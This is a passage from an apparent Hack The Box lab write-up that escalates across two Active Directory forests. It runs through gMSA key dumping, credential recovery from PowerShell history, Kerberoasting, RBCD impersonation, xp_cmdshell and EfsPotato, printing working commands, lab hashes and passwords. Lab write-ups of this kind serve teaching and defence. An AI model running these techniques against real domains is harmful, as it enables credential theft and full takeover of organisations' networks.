The graph shows that the `IT@PING.HTB` group owns the `GMSA MANAGERS@PONG.HTB` group. Since `c.roberts` is a member of `IT`, the practical route is to use that ownership to grant the **trusted PING SID** the rights needed to join `gMSA Managers`.

Before modifying the group, we request a Kerberos ccache manually with Impacket. This avoids the RC4 negotiation used by the current `bloodyAD` password path and gives us a ticket that can authenticate to the `PONG` DC.

```sh
❯ getTGT.py ping.htb/'c.roberts':'AssumedBreach123' -dc-ip $DC_IP
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in c.roberts.ccache
```

---
### Reading the PONG gMSA Through Cross-Forest Group Control

We'll grant `IT@PING.HTB` **GenericAll** over `GMSA MANAGERS@PONG.HTB`. Since the `IT` group belongs to the `PING.HTB` forest and does not exist as a native object in `PONG.HTB`, we'll reference it by its SID.

We can obtain the SID directly from `DACLhound` by clicking on the `IT@PING.HTB` object in the graph. The object details panel displays the group's SID, which we can then use in the cross-forest `bloodyAD` command. We could also target `c.roberts` directly by retrieving and using the user's SID in the same way.

```sh
❯ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC2.pong.htb -d ping.htb -k add genericAll 'gMSA Managers' 'S-1-5-21-750635624-2058721901-1932338391-2618'
[+] S-1-5-21-750635624-2058721901-1932338391-2618 has now GenericAll on gMSA Managers
```

The cross-forest SID now has `GenericAll` over `gMSA Managers`. This gives us control of the group object, but it does not automatically make the foreign principal a valid group member.

Next, we'll add ourselves to the group so we can read the gMSA password.

We'll try to add `IT@PING.HTB` to `GMSA MANAGERS@PONG.HTB` (or add `c.roberts` directly by SID), but the Domain Controller returns `ERROR_DS_GLOBAL_CANT_HAVE_CROSSDOMAIN_MEMBER`: a global group cannot have a cross-domain member.


```sh
❯ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC2.pong.htb -d ping.htb -k add groupMember 'gMSA Managers' 'S-1-5-21-750635624-2058721901-1932338391-2618'

<SNIP>

badldap.commons.exceptions.LDAPModifyException: unwillingToPerform for CN=gMSA Managers,CN=Users,DC=pong,DC=htb (Attr) — Reason:(ERROR_DS_GLOBAL_CANT_HAVE_CROSSDOMAIN_MEMBER) A global group cannot have a cross-domain member.
```

The first membership attempt fails because `gMSA Managers` is a **Global Security Group**. Global groups cannot contain members from another domain, so we inspect and change the group scope before retrying.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110011048.png)

```sh
❯ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC2.pong.htb -d ping.htb -k get object 'gMSA Managers' --attr groupType

distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
groupType: -2147483646
```

We need to change to **Security Universal Group** (`-2147483640`):

```sh
❯ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC2.pong.htb -d ping.htb -k set object 'gMSA Managers' groupType -v '-2147483640'
[+] gMSA Managers's groupType has been updated
```

The original value `-2147483646` identifies a global security group. We first try the universal security-group value `-2147483640`, which permits membership across domains in many configurations.


We'll try again after changing the group type.

```sh
❯ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC2.pong.htb -d ping.htb -k add groupMember 'gMSA Managers' 'S-1-5-21-750635624-2058721901-1932338391-2618'

<SNIP>

badldap.commons.exceptions.LDAPModifyException: unwillingToPerform for CN=gMSA Managers,CN=Users,DC=pong,DC=htb (Attr) — Reason:(ERROR_DS_NO_FPO_IN_UNIVERSAL_GROUPS) Foreign security principals cannot be members of universal groups.
```

That attempt fails for a different reason: this directory does not allow the foreign security principal to be placed in a universal group. A domain-local security group is the compatible scope for a foreign principal, so we set `groupType` to `-2147483644` and retry.


![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110011611.png)


So we'll change it to **Domain Local Security Group** (`-2147483644`):


```sh
❯ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC2.pong.htb -d ping.htb -k set object 'gMSA Managers' groupType -v '-2147483644'
[+] gMSA Managers's groupType has been updated
```


This time the cross-domain principal can be added successfully.


```sh
❯ KRB5CCNAME=c.roberts.ccache bloodyAD --host DC2.pong.htb -d ping.htb -k add groupMember 'gMSA Managers' 'S-1-5-21-750635624-2058721901-1932338391-2618'
[+] S-1-5-21-750635624-2058721901-1932338391-2618 added to gMSA Managers
```

The cross-domain SID is now a member of `gMSA Managers`. Because that group is listed in `PrincipalsAllowedToReadPassword` for `Pong_gMSA$`, `c.roberts` can request the managed service account credentials through LDAP.



We'll retrieve the gMSA password.

```sh
❯ nxc ldap DC2.pong.htb -u 'c.roberts' -p 'AssumedBreach123' -d ping.htb -k --gmsa
LDAP        DC2.pong.htb    389    DC2              [*] None (name:DC2) (domain:ping.htb) (signing:Unknown) (channel binding:No TLS cert) (NTLM:False)
LDAP        DC2.pong.htb    389    DC2              [+] ping.htb\c.roberts:AssumedBreach123
LDAP        DC2.pong.htb    389    DC2              [*] Getting GMSA Passwords
LDAP        DC2.pong.htb    389    DC2              Account: Pong_gMSA$           NTLM: ddaefdc9add0e45601ce21583f3d8eda     PrincipalsAllowedToReadPassword: gMSA Managers
LDAP        DC2.pong.htb    389    DC2              Account: Pong_gMSA$           aes128-cts-hmac-sha1-96: bf541a9541aeeafa90c2efadcfc7b8fa
LDAP        DC2.pong.htb    389    DC2              Account: Pong_gMSA$           aes256-cts-hmac-sha1-96: 056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb
```


The gMSA read returns an NTLM hash plus AES128/AES256 Kerberos keys. The hash alone cannot be used because the PONG KDC rejects RC4, so the AES256 key is the credential we will use for Kerberos authentication.

The NTLM hash is not enough here, the KDC returns `KDC_ERR_ETYPE_NOSUPP`.

```sh
❯ nxc ldap DC2.pong.htb -u 'Pong_gMSA$' -H 'ddaefdc9add0e45601ce21583f3d8eda' -k
LDAP        DC2.pong.htb    389    DC2              [*] None (name:DC2) (domain:pong.htb) (signing:Unknown) (channel binding:No TLS cert) (NTLM:False)
LDAP        DC2.pong.htb    389    DC2              [-] pong.htb\Pong_gMSA$:ddaefdc9add0e45601ce21583f3d8eda KDC_ERR_ETYPE_NOSUPP
```

The hash is valid material, but it maps to RC4 and the target-side policy rejects that encryption type. We therefore switch to the AES256 key returned by the gMSA read.

There are policies disabling NTLM and RC4.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110012000.png)

The AES256 key works.

```sh
❯ nxc ldap DC2.pong.htb -u 'Pong_gMSA$' --aesKey 056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb
LDAP        DC2.pong.htb    389    DC2              [*] None (name:DC2) (domain:pong.htb) (signing:Unknown) (channel binding:No TLS cert) (NTLM:False)
LDAP        DC2.pong.htb    389    DC2              [+] pong.htb\Pong_gMSA$:056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb
```

---
## Shell as C.Carlssen on DC2.pong.htb
### JEA Access as Pong_gMSA$ on DC1.ping.htb

We can now query the account itself and use its description to understand where the managed service account is intended to authenticate.

The account description contains a reference to JEA on `DC1`.

```sh
❯ bloodyAD --host DC2.pong.htb -d pong.htb -u 'Pong_gMSA$' -p '056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb' -f aes -k get object 'Pong_gMSA$' --attr description

distinguishedName: CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb
description: JEA Enabled gMSA on DC1
```

The description points to a JEA endpoint on `DC1`. That is valuable because the gMSA is not a normal unrestricted WinRM administrator; we need to discover the exact session configuration exposed to it.

> **Just Enough Administration (JEA)** is a Windows PowerShell security feature that restricts remote administrative sessions to a predefined set of commands, roles and capabilities. Instead of receiving a full PowerShell session, the user is connected to a constrained endpoint defined by a session configuration file (`.pssc`).
{: .prompt-info }

We'll request a TGT for `Pong_gMSA$`.

```sh
❯ getTGT.py pong.htb/'Pong_gMSA$' -aesKey 056576eb8c44f358953e84546f1fc05c3fe52f340df094e2f96b04990d4657bb -dc-ip 192.168.2.2
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in Pong_gMSA$.ccache
```

The TGT is stored as `Pong_gMSA$.ccache`, which we pass to the JEA-aware WinRM client for the next tests.

We can use the following JEA-aware WinRM client: [JEA-Shell](https://github.com/tristanqtn/JEA-Shell). It accepts the ccache directly and lets us specify a PowerShell session endpoint.

When we try to access it, we get `Access is denied`.

```sh
❯ jea_shell.py --host DC1.ping.htb --ccache 'Pong_gMSA$.ccache'  --whoami

...<SNIP>...

pypsrp.exceptions.WSManFaultError: Received a WSManFault message. (Code: 5, Machine: DC1.ping.htb, Reason: Access is denied.)
```

The ticket authenticates successfully, but the default WinRM endpoint rejects the session with authorization error `Code: 5`. This separates authentication from authorization: the gMSA is valid, but we have not selected the JEA endpoint that grants it access.

[Microsoft's documentation](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/session-configurations?view=powershell-7.6) explains that the session configuration is stored in a `.pssc` file.

JEA session definitions are registered from `.pssc` files. Finding the configuration file on the server should reveal the endpoint name and its language restrictions.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110225710.png)

We'll look for the `.pssc` file, which is normally stored under `C:\Windows\System32\WindowsPowerShell\v1.0\SessionConfig\`.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110225531.png)

We find the `.pssc` file and identify its endpoint as `Restricted`, since the filename follows the `<ConfigurationName>_<GUID>.pssc` format.

The filename identifies the endpoint as `Restricted`. We read the file to confirm the endpoint name and the security mode instead of guessing a WinRM URL.

```powershell
*Evil-WinRM* PS C:\Windows\System32\WindowsPowerShell\v1.0\SessionConfig> ls


    Directory: C:\Windows\System32\WindowsPowerShell\v1.0\SessionConfig


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         1/17/2026   3:44 AM            441 restricted_e26939b6-819a-496e-be9a-dfb45427c765.pssc
```


```powershell
*Evil-WinRM* PS C:\Windows\System32\WindowsPowerShell\v1.0\SessionConfig> type restricted_e26939b6-819a-496e-be9a-dfb45427c765.pssc
@{

# Version number of the schema used for this document
SchemaVersion = '2.0.0.0'

# ID used to uniquely identify this document
GUID = 'e26939b6-819a-496e-be9a-dfb45427c765'

# Author of this document
Author = 'Administrator'

# Session type defaults to apply for this session configuration. Can be 'RestrictedRemoteServer' (recommended), 'Empty', or 'Default'
SessionType = 'RestrictedRemoteServer'
LanguageMode = 'ConstrainedLanguage'
}
```

The configuration confirms a `RestrictedRemoteServer` session with `ConstrainedLanguage`. That explains why the unrestricted endpoint failed and why the client must request `-endpoint Restricted`.

Once we target the correct endpoint, the connection works. We now have an authenticated JEA session as `pong\Pong_gMSA$`, limited to the commands exposed by that endpoint.

```sh
❯ jea_shell.py --host DC1.ping.htb --ccache 'Pong_gMSA$.ccache' --endpoint Restricted --whoami
[+] Running as: pong\Pong_gMSA$
```

The tool provides several useful options.

```sh
❯ jea_shell.py --help
usage: jea_shell.py [-h] --host HOST --ccache CCACHE [--krb5 PATH] [--endpoint NAME] [--port PORT] [--ssl] [--whoami] [--jea-commands] [--exec SCRIPT] [--history USER [USER ...]] [--read PATH] [--ls PATH] [--shell]

Kerberos WinRM shell — JEA-aware, CLM-compatible

options:
  -h, --help            show this help message and exit

connection:
  --host HOST           Target hostname or IP
  --ccache CCACHE       Kerberos ccache file
  --krb5 PATH           krb5.conf to use (default: /etc/krb5.conf)
  --endpoint NAME       JEA configuration name (omit for unrestricted PowerShell)
  --port PORT           WinRM port (default: 5985)
  --ssl                 Use HTTPS (auto-switches to 5986)

actions:
  --whoami              Show current identity
  --jea-commands        List commands in JEA endpoint
  --exec SCRIPT         Run a single PowerShell script
  --history USER [USER ...]
                        Read PSReadLine history for users
  --read PATH           Read a remote file
  --ls PATH             List a remote directory
  --shell               Interactive pseudo-shell
```

The `--history` and `--read` actions are especially useful here. They let us inspect files available to the JEA identity without requiring a full interactive PowerShell session, which is appropriate for a constrained-language endpoint.

---
### Recovering C.Carlssen's Credentials through PSHistory

We'll read the current user's `ConsoleHost_history.txt`. It contains credentials for `C.CARLSSEN@PONG.HTB`.

```sh
❯ jea_shell.py --host DC1.ping.htb --ccache 'Pong_gMSA$.ccache' --endpoint Restricted --history 'Pong_gMSA$'

[*] History for Pong_gMSA$:
ls
ls -force
hostname
whoami
whoami /all
Get-ExecutionPolicy

...<SNIP>...

$c = New-object System.management.automation.pscredential("pong\c.carlssen,$(convertto-securestring -asplaintext -force "A()DUJ!@414"))
```

The PowerShell history contains a plaintext `PSCredential` construction for `pong\c.carlssen`. This is the credential leak we were looking for: the JEA restriction protects command execution, but it does not protect sensitive data written to the user's history file.

The credentials are valid.

```sh
❯ nxc ldap DC2.pong.htb -u 'c.carlssen' -p 'A()DUJ!@414' -k
LDAP        DC2.pong.htb    389    DC2              [*] None (name:DC2) (domain:pong.htb) (signing:Unknown) (channel binding:No TLS cert) (NTLM:False)
LDAP        DC2.pong.htb    389    DC2              [+] pong.htb\c.carlssen:A()DUJ!@414
```

The LDAP check validates the recovered password against the `PONG` KDC. The graph also shows that `C.CARLSSEN@PONG.HTB` belongs to `REMOTE MANAGEMENT USERS@PONG.HTB`, which should allow a normal WinRM session on `DC2.pong.htb`.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261111004528.png)

We'll request a TGT for `C.CARLSSEN@PONG.HTB` and retrieve `user.txt`.

```sh
❯ getTGT.py pong.htb/'C.Carlssen':'A()DUJ!@414' -dc-ip 192.168.2.2
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in C.Carlssen.ccache
```

The TGT is saved as `C.Carlssen.ccache` and will be used for Kerberos WinRM authentication to `DC2.pong.htb`.


```sh
❯ KRB5CCNAME=C.Carlssen.ccache evil-winrm -i DC2.pong.htb -r pong.htb

Evil-WinRM shell v3.7

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents> type ../Desktop/user.txt
a5177f91491743002099b3765071888a
```

---
## Domain Admin on PONG.HTB
### MSSQL Access Through RBCD

Back in `DACLhound`, we now have a clear attack path.

The route starts with `C.CARLSSEN@PONG.HTB` and `IT SERVICE ADMINS@PONG.HTB`. That group can write to `SVC_SQL@PONG.HTB`, and the account is associated with MSSQL on `DC2.pong.htb`. We will first check whether the service is reachable and whether its SPN gives us a useful Kerberos attack surface.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110230623.png)


As `C.CARLSSEN@PONG.HTB`, we are members of `IT SERVICE ADMINS@PONG.HTB`. This group has **GenericWrite** over `SVC_SQL@PONG.HTB`, which is SQLAdmin on `DC2$@PONG.HTB`.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110230911.png)


We can see that MSSQL is exposed on `DC2.pong.htb`. MSSQL is exposed on TCP/1433 and identifies itself as SQL Server 2022.

```sh
❯ nxc mssql DC2.pong.htb
MSSQL       192.168.2.2     1433   None             [*] None (2022 RTM 16.0.1000) (name:DC2.pong.htb) (domain:) (EncryptionReq:False) (NTLM:False)
```

The account has an SPN configured.

```sh
❯ KRB5CCNAME=C.Carlssen.ccache bloodyAD --host DC2.pong.htb -d pong.htb -k get object 'svc_sql' --attr servicePrincipalName

distinguishedName: CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb
servicePrincipalName: mssqlsvc/dc2.pong.htb
```

The `mssqlsvc/dc2.pong.htb` SPN belongs to `SVC_SQL@PONG.HTB`. That means the KDC can issue a service ticket encrypted with the account's long-term key, allowing us to test a Kerberoasting path.

We'll perform a Kerberoasting request.

```sh
❯ KRB5CCNAME=C.Carlssen.ccache GetUserSPNs.py pong.htb/'C.Carlssen' -k -no-pass -dc-ip 192.168.2.2 -dc-host DC2 -request-user svc_sql -output svc_sql.hash
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName   Name     MemberOf  PasswordLastSet             LastLogon                   Delegation
---------------------  -------  --------  --------------------------  --------------------------  ----------
mssqlsvc/dc2.pong.htb  svc_sql            2026-01-16 15:25:30.915079  2026-11-10 07:48:33.890676
```

The request produces a ticket for `svc_sql` and saves it to `svc_sql.hash`. The ticket is an AES-based `$krb5tgs$18` hash, which is substantially more expensive to crack than an RC4 Kerberoast and is not immediately useful without the password.

The ticket uses encryption type 18, which is very slow to crack.

```sh
❯ cat svc_sql.hash
$krb5tgs$18$svc_sql$PONG.HTB$*pong.htb/svc_sql*$56217f40623f6ef3defcb34d$b8707b6d5c00838b2408d810aa201c90e3fbd69d3cbcbd31a0c0271f3a9d20d42ab5508232e2425d5fcd15affe4c7e205d8b99dd09a4c80b7dafbb8366efdcc9aff987a457de1ed46767dfbf4e19663072519aac7ae7ac6d43ef401c21110bbfe88cf83c3fe3d331e335185b19e18cd2a015d3623e16bbdb950a297b3840fc793c80fdd44ec0e8422fd65c2d87c177e7a7f7daa6850b7868cce454bdcb6f7f631477344aeaaa7da0ea8b13c361acc7b7b7074365c35e8cd08ce5cb532a5635b3ead1e495708e11f01d81a8b95d3dc0c2438056f907e4b997969e0788b218a5938558f0f57d72df0b6fa1550e25674e58877ca2e47aaca4d4fa14b5023b84e602db3ae74671efeb6bfa50483ce54ee4f200a5436943e9277732bbe296127a0b1700cb5e86c48e466c22c781f69ab9ce97883d6c9f9cedd746aa4815a17516e545d34d98eb53e083e7efce570a8debd16bacbfe1cf13f370f5682edb56d2eb6e7951185fb9970b2d8ce23f64293864919d176d0448593746c6754e183329a4b761922d557d0c7744760029145e8d5f7d7e5c7a8130660805e3e82bddeb8d2565eefe3db9ca3eac0841d1b56685466399cdd93b026ecda737f4f3fea76fa540c776f7d4be29a5db0ffb9c3259c53f04b0630e1b14fdaa1dae080c3c22fa65c75797980fd01bd817274012ad2403bf2944f32ad6b245eadd748e825b43917d35ead86cf65536ce47cb2cc026c6b20a964a0c07b44ab0f171d99b1df9b43544ec356f02802dca8f224aaece8d2698cce306fc44da08b51065169ca118cd22293f95a72cbbd6fc0aad3df344f05c96a2846235c0ab80028631d5dd7bc52de082d0f133de31c279296d11891c53718422370132db14a40c137f1e9b477c5ecd92231c7e6ee9fe48a092f6ce312453d16d3683ae187e668dbdf4a1b56e98fe46f7f9ced24c85e407bb7080f75b7b0aaa98fce1f0be53b4f1323b279da03f7084fb7ba03fc8eab229e9b155642234b6580babacbd79febf5a2dbcfee52f94013c8ff7607d67ba1e0d3215ba0445fa6bd20999bec10720bd1a5006e040cf0f7512e63f26b7fc69722ad8a9199256c846eff2423f85694a361019b611a60fc454c0e79be9611d9801fb7f9855aa98e737ec06bf702f570ea523c2793b5ecbe03e6c1a339344e348eaff7bb84c46edef043ef5160df1c827888e46c4e2ad986e9539a681823a8f79c37c9973566c62fb1511b34e4b9be78c9257caa1c0cab6cb19827a1f056cecc1381937f6e24f032a0563919cca7c9238867c86966aca05f9198b3b554a6593a399216c1b126994b127cc44011456b1c6649ff0508a92e419b9db3b14fa61e15896aca013a94624c5437ef2f08af1b26156a95bfc339c8592fcafe9980e66580742262bc94b1b322a5ebef8eb6ac237e363bfa9bc1c75b533aa97e1d987be6dde80566dc66bf4eb910f6606998ebdcb1ff67fa6ed57be02c32c
```

However, we have **GenericWrite**, so we can downgrade the account through `msDS-SupportedEncryptionTypes`.

```sh
❯ KRB5CCNAME=C.Carlssen.ccache bloodyAD --host DC2.pong.htb -d pong.htb -k set object 'svc_sql' msDS-SupportedEncryptionTypes -v 4
[+] svc_sql's msDS-SupportedEncryptionTypes has been updated
```

The write succeeds, so we query the attribute back to confirm that the KDC will see the requested RC4 setting before we repeat the Kerberoast request.

```sh
❯ KRB5CCNAME=C.Carlssen.ccache bloodyAD --host DC2.pong.htb -d pong.htb -k get object 'svc_sql' --attr msDS-SupportedEncryptionTypes

distinguishedName: CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb
msDS-SupportedEncryptionTypes: 4
```

Setting the attribute to `4` requests RC4-HMAC for the service account. We verify the attribute before repeating the roast so that the change is evidenced rather than assumed.

The problem is that a GPO disables NTLM/RC4.

```sh
❯ KRB5CCNAME=C.Carlssen.ccache GetUserSPNs.py pong.htb/'C.Carlssen' -k -no-pass -dc-ip 192.168.2.2 -dc-host DC2 -request-user svc_sql -output svc_sql.hash
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

ServicePrincipalName   Name     MemberOf  PasswordLastSet             LastLogon                   Delegation
---------------------  -------  --------  --------------------------  --------------------------  ----------
mssqlsvc/dc2.pong.htb  svc_sql            2026-01-16 15:25:30.915079  2026-11-10 07:48:33.890676


[-] Principal: pong.htb\svc_sql - Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
```

The downgrade does not help because the domain policy still refuses RC4. We'll therefore discard this route.

We'll try RBCD instead, since we can write to `msDS-AllowedToActOnBehalfOfOtherIdentity`.

RBCD lets a controlled front-end principal request service tickets on behalf of another user to a back-end service. Here the writable attribute is on `SVC_SQL@PONG.HTB`, so the intended target service is MSSQL on `DC2.pong.htb`.

The `MachineAccountQuota` is not available.

```sh
❯ nxc ldap DC2.pong.htb -u 'c.carlssen' -p 'A()DUJ!@414' -k -M maq
LDAP        DC2.pong.htb    389    DC2              [*] None (name:DC2) (domain:pong.htb) (signing:Unknown) (channel binding:No TLS cert) (NTLM:False)
LDAP        DC2.pong.htb    389    DC2              [+] pong.htb\c.carlssen:A()DUJ!@414
MAQ         DC2.pong.htb    389    DC2              [*] Getting the MachineAccountQuota
MAQ         DC2.pong.htb    389    DC2              MachineAccountQuota: 0
```

The RBCD prerequisites are summarized in [The Hacker Recipes](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd): we need a controlled principal with an SPN, a computer-style account, or the SPN-less U2U variant.

We need one of the following options:

- a user account having a `ServicePrincipalName` set
- an account with a trailing `$` in the `sAMAccountName` (i.e. a computer accounts)
- any other account and conduct [SPN-less RBCD](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd#rbcd-on-spn-less-users) with [U2U (User-to-User) authentication](https://www.thehacker.recipes/ad/movement/kerberos/#user-to-user-authentication)

We could use the second option because we control `Pong_gMSA$`, or use **SPN-less RBCD**.

`PONG_GMSA$@PONG.HTB` has the trailing `$`, so it can act as the controlled delegation principal even though it is a managed service account. We write that principal into the RBCD descriptor of `SVC_SQL@PONG.HTB` and then test which users can be delegated to MSSQL.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110235002.png)

The RBCD write succeeds: `PONG_GMSA$@PONG.HTB` is allowed to use S4U2Proxy against `SVC_SQL@PONG.HTB`. We will first test whether the path can impersonate a highly privileged account.

```sh
❯ KRB5CCNAME=C.Carlssen.ccache bloodyAD --host DC2.pong.htb -d pong.htb -k add rbcd 'svc_sql' 'Pong_gMSA$'
[!] No security descriptor has been returned, a new one will be created
[+] Pong_gMSA$ can now impersonate users on svc_sql via S4U2Proxy
[+] e.g. badS4U2proxy 'kerberos+ccache://pong.htb\None:C.Carlssen.ccache@DC2.pong.htb/?serverip=192.168.2.2&dc=192.168.2.2' 'HOST/svc_sql@pong.htb' 'Administrator@pong.htb'
```

We'll try S4U2Self while impersonating `Administrator`, but the KDC rejects it.

```sh
❯ KRB5CCNAME='Pong_gMSA$.ccache' getST.py pong.htb/'Pong_gMSA$' -k -no-pass -dc-ip 192.168.2.2 -spn MSSQLSvc/DC2.pong.htb -impersonate Administrator
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[-] Kerberos SessionError: KDC_ERR_BADOPTION(KDC cannot accommodate requested option)
[-] Probably SPN is not allowed to delegate by user Pong_gMSA$ or initial TGT not forwardable
```

`KDC_ERR_BADOPTION` occurs during S4U2Proxy, after S4U2Self has started. This proves the account and ticket are usable, but the requested impersonation/service combination is not permitted.

In `DACLhound`, we can see that `C.ADAM@PONG.HTB` and `P.REINER@PONG.HTB` are members of `DATABASE ADMINS@PONG.HTB`.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261111000826.png)

We'll impersonate `c.adam`, which works. `c.adam` is a member of `DATABASE ADMINS`, so this identity is a better fit for the MSSQL service than `Administrator` in the failed request.

```sh
❯ KRB5CCNAME='Pong_gMSA$.ccache' getST.py pong.htb/'Pong_gMSA$' -k -no-pass -dc-ip 192.168.2.2 -spn MSSQLSvc/DC2.pong.htb -impersonate c.adam
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

[*] Impersonating c.adam
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in c.adam@MSSQLSvc_DC2.pong.htb@PONG.HTB.ccache
```

The successful S4U2Self/S4U2Proxy chain saves a service ticket for `MSSQLSvc/DC2.pong.htb` while presenting `c.adam` as the client identity. We can now use that ccache with the Impacket MSSQL client.

We'll connect to MSSQL.

```sh
❯ KRB5CCNAME=c.adam@MSSQLSvc_DC2.pong.htb@PONG.HTB.ccache mssqlclient.py DC2.pong.htb -k -no-pass
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC2): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (pong\C.Adam  dbo@master)>
```

Kerberos authentication succeeds and the SQL prompt identifies us as `pong\C.Adam`. Because this account is a database administrator, the next step is to enable the server-side command execution feature.

We'll enable `xp_cmdshell`.

```sh
SQL (pong\C.Adam  dbo@master)> enable_xp_cmdshell
INFO(DC2): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(DC2): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
```

The `xp_cmdshell` output executes as `pong\svc_sql` on `DC2.pong.htb`, not as the impersonated database user. This service account has `SeImpersonatePrivilege`, which is the local privilege-escalation primitive needed for EfsPotato.

```sh
SQL (pong\C.Adam  dbo@master)> xp_cmdshell whoami /all
output
--------------------------------------------------------------------------------
NULL
USER INFORMATION
----------------
NULL
User Name    SID
============ ==============================================
pong\svc_sql S-1-5-21-2410575906-3092493790-2123333151-1119
NULL
NULL
GROUP INFORMATION
-----------------
NULL
Group Name                                 Type             SID                                                             Attributes
========================================== ================ =============================================================== ==================================================
Everyone                                   Well-known group S-1-1-0                                                         Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                                    Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                                    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                       Well-known group S-1-5-6                                                         Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                              Well-known group S-1-2-1                                                         Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                                        Mandatory group, Enabled by default, Enabled group
NT SERVICE\MSSQLSERVER                     Well-known group S-1-5-80-3880718306-3832830129-1677859214-2598158968-1052248003 Enabled by default, Enabled group, Group owner
LOCAL                                      Well-known group S-1-2-0                                                         Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1                                                        Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288
NULL
NULL
PRIVILEGES INFORMATION
----------------------
NULL
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

---
### SYSTEM on DC2.pong.htb with EfsPotato

We'll upload [EfsPotato](https://github.com/zcgonvh/EfsPotato), a proof of concept that abuses `SeImpersonatePrivilege` through the MS-EFSR named pipe.

EfsPotato abuses `SeImpersonatePrivilege` through the MS-EFSR named pipe. The source is uploaded through the SQL client, and the output verifies the MD5 after decoding so we know the file was transferred intact.

```sh
SQL (pong\C.Adam  dbo@master)> upload /opt/resources/windows/SeImpersonatePrivilege/EfsPotato.cs C:/ProgramData/EfsPotato.cs
[+] Data length (b64-encoded): 33.13 KB with MD5: 840ae9add5e8abb702256586292ad13b
[+] Uploading...
[+] Uploaded
[+] certutil -decode "C:/ProgramData/EfsPotato.cs.b64" "C:/ProgramData/EfsPotato.cs"
[+] del "C:/ProgramData/EfsPotato.cs.b64"
[+] certutil -hashfile "C:/ProgramData/EfsPotato.cs" MD5
[+] MD5 hashes match
```

The .NET Framework compiler is present on `DC2.pong.htb`, so we compile the source locally on the target and write the executable to `C:\ProgramData\EfsPotato.exe`.

We'll compile `EfsPotato`.

```sh
SQL (pong\C.Adam  dbo@master)> xp_cmdshell "C:\Windows\Microsoft.Net\Framework\v4.0.30319\csc.exe /out:C:\ProgramData\EfsPotato.exe C:\ProgramData\EfsPotato.cs -nowarn:1691,618"
output
--------------------------------------------------------------------------------
                               r version 4.8.4161.0
for C# 5
                         orporation. All rights reserved.

